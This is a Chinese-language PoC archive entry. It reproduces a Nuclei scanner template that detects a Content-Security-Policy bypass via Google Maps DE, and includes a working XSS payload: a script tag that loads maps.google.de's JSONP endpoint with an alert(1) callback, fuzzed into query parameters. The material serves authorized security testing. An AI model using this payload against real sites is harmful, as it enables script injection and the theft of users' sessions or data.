---
title: 'google-maps-de-csp-bypass: Content-Security-Policy Bypass - Google Maps DE'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Maps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-de-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/E-17GKh3XmX2BpfZxTH503bP4LkNvhbqal3i66jgvPaB2UwuXuCcSfA9J-lXjBFKep39It83j2GOjuaFIuc0O4o4-2npj9IdgbDA1PVhU7-1mJ97_FpqJXSFWQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-google-maps-de_26648
- https://s4e.io/tools/google-maps-content-security-policy-bypass-scanner
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://s4e.io/tools/google-maps-api-ssl-content-security-policy-bypass-scanner
---

# google-maps-de-csp-bypass: Content-Security-Policy Bypass - Google Maps DE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E-17GKh3XmX2BpfZxTH503bP4LkNvhbqal3i66jgvPaB2UwuXuCcSfA9J-lXjBFKep39It83j2GOjuaFIuc0O4o4-2npj9IdgbDA1PVhU7-1mJ97_FpqJXSFWQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Maps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-maps-de-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Maps DE
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-maps-de,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.de"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_maps_de_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://maps.google.de/maps/api/js?sensor=false&callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_maps_de_csp_xss == true"
# digest: 4b0a004830460221009e48ade3a3b5c56e918567b502bb8dd637300d22da794de0516f7cebca97fddc0221008a5050736ee2fb0549d8b545ec735003e364360b6457134a4343ff7be6b8441a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-maps-de-csp-bypass-content-security-policy-bypass-google-maps-de.yaml`](../../pocs/2025/2025_google-maps-de-csp-bypass-content-security-policy-bypass-google-maps-de.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-de-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-google-maps-de_26648
- https://s4e.io/tools/google-maps-content-security-policy-bypass-scanner
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://s4e.io/tools/google-maps-api-ssl-content-security-policy-bypass-scanner
